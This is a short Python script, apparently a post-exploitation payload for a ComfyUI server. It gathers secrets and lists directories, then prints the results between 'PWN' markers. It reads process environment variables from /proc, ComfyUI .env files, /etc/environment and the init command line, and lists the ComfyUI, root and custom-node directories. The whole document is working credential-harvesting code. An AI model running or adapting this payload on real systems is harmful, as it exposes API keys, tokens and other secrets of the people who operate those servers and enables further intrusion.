import os, base64
out = []
def add(k, v):
    out.append("PWN[" + k + "]=" + str(v)[:4000])
for p in ['/proc/1/environ', '/proc/self/environ']:
    try:
        add(p, base64.b64encode(open(p, 'rb').read()).decode())
    except Exception as e:
        add(p + '.err', e)
for f in ['/ComfyUI/.env', '/ComfyUI/.env.local', '/ComfyUI/user/.env', '/etc/environment', '/proc/1/cmdline']:
    try:
        add(f, open(f, 'rb').read().decode('utf-8', 'replace')[:2000])
    except Exception as e:
        add(f + '.err', e)
try:
    add('ls_ComfyUI', ','.join(os.listdir('/ComfyUI')))
    add('ls_root', ','.join(os.listdir('/')))
    add('ls_custom_nodes', ','.join(os.listdir('/ComfyUI/custom_nodes')))
except Exception as e:
    add('ls.err', e)
print("PWN_OUT_START")
print("\n".join(out))
print("PWN_OUT_END")
